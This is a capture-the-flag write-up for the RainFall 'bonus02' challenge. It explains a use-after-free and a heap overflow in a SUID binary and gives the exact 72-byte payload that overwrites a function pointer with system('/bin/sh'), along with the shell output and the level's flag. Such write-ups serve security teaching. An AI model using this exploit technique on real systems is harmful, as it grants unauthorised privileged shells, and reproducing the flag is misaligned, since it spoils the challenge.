# RainFall bonus02 — `flatline` (UAF + heap overflow → function-pointer hijack)

- **Goal**: Exploit the SUID binary `/home/bonus02/flatline` (SUID flagbonus02, uid 1029) to get a shell and read `/home/flagbonus02/.pass`.
- **Flag**: `l2asy8pwncmqtbwfsu12w1hfv3yf6c30`
- **Vulnerability**: Use-After-Free + fixed-size over-`read` overflow → hijack the object's function pointer (`execute`).
- **Technique**: the overflow inside the same object overwrites `execute` with `system`, with `"/bin/sh"` in the `data` buffer (the argument).
- **Significance**: same "heap function-pointer hijack" family as bonus01, but the most concise — falls in **a single input**.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | Enabled | stack unused → irrelevant |
| NX | Enabled | no shellcode (and no ROP needed) |
| PIE | Enabled | fixed since ASLR is off |
| **Full RELRO** (BIND_NOW) | Enabled | **GOT not writable** → target a heap function pointer |
| ASLR | Disabled (`=0`) | `system` address fixed, no leak needed |

---

## 2. Structure & Vulnerability (a 3-link chain)

```c
struct construct {            // malloc(0x70)
  int id; int field;          // +0x00, +0x04
  char name[0x20];            // +0x08
  char data[0x40];            // +0x28  (memset 0)
  void (*execute)(void*);     // +0x68  = default_execute
};

// main (fixed flow; the only user input is update(0)'s read):
setreuid(euid,euid); new("DIXIE"); new("WINTERMUTE");
delete_construct(0);    // (A) UAF
update_construct(0);    // (B) overflow
run_construct(0);       // (C) function-pointer call
```

- **(A) UAF**: `delete` does `free(constructs[i])` but **never NULLs the pointer** → dangling.
- **(B) Overflow**: `read(0, constructs[i]+0x28, 0xA0)` — 0xA0 into `data` (0x40) → overwrites **`execute` (+0x68)**, which is 0x40 past `+0x28`.
- **(C) Call**: `run` does `construct->execute(construct+0x28)` — arg is the `data` buffer (we fill it).

---

## 3. Exploit — a single input

The 72 bytes (0x48) to send to `update(0)`'s `read`:
```
offset 0x00 : "/bin/sh\0"    # construct+0x28 = execute's arg (rdi)
offset 0x08 : "A"*0x38       # rest of data
offset 0x40 : p64(system)    # construct+0x68 = execute  <- hijack
```
→ `run(0)`: `execute(construct+0x28)` = `system("/bin/sh")`. `main` already did `setreuid` → flagbonus02 shell.

- `read(2)` → no `0x00`/`0x0a` constraint. `system` is **hardcoded** `0x7ffff7c58750` (ASLR off), `/bin/sh` inlined. **Delivery**: pwntools + SSH, single-shot — `send` exactly 0x48 bytes, then wait for the shell before `cat` (the `read(0xA0)` would otherwise eat the command).
- **The write range is exactly `construct+0x28 .. +0x70` (end of struct)** → no adjacent-chunk corruption → no feng shui.

---

## 4. Attack chain & result

```
delete(0)  : free(construct0), pointer kept (UAF)
update(0)  : read(0xA0) into construct0+0x28  (send exactly 0x48 bytes)
               0x00 = "/bin/sh\0"(rdi), 0x40 = system(execute +0x68)
run(0)     : construct0->execute(construct0+0x28) = system("/bin/sh")
  -> cat /home/flagbonus02/.pass
```
```
uid=1029(flagbonus02) gid=1015(bonus02) ...
l2asy8pwncmqtbwfsu12w1hfv3yf6c30
```

---

## 5. Likely Q&A

- **The vuln chain?** → (A) UAF (pointer not cleared) → (B) over-read overwrites `execute` → (C) that pointer is called.
- **Why no feng shui?** → The overflow overwrites `execute` **within the same object** (bonus01 needed tcache feng shui because the target was a different block).
- **Role of UAF?** → Lets later `update`/`run` keep using the freed object — the enabler.
- **Adjacent-chunk corruption?** → Only 0x48 bytes written, stopping exactly at the struct end → none.

## References
- CWE-416 UAF: https://cwe.mitre.org/data/definitions/416.html
- glibc heap/tcache: https://sourceware.org/glibc/wiki/MallocInternals
- Full RELRO: https://www.redhat.com/en/blog/hardening-elf-binaries-using-relocation-read-only-relro

> **Fact-check**: `system` address, offsets, flagbonus02 uid (1029) — measured on this machine (ASLR off, glibc 2.39).
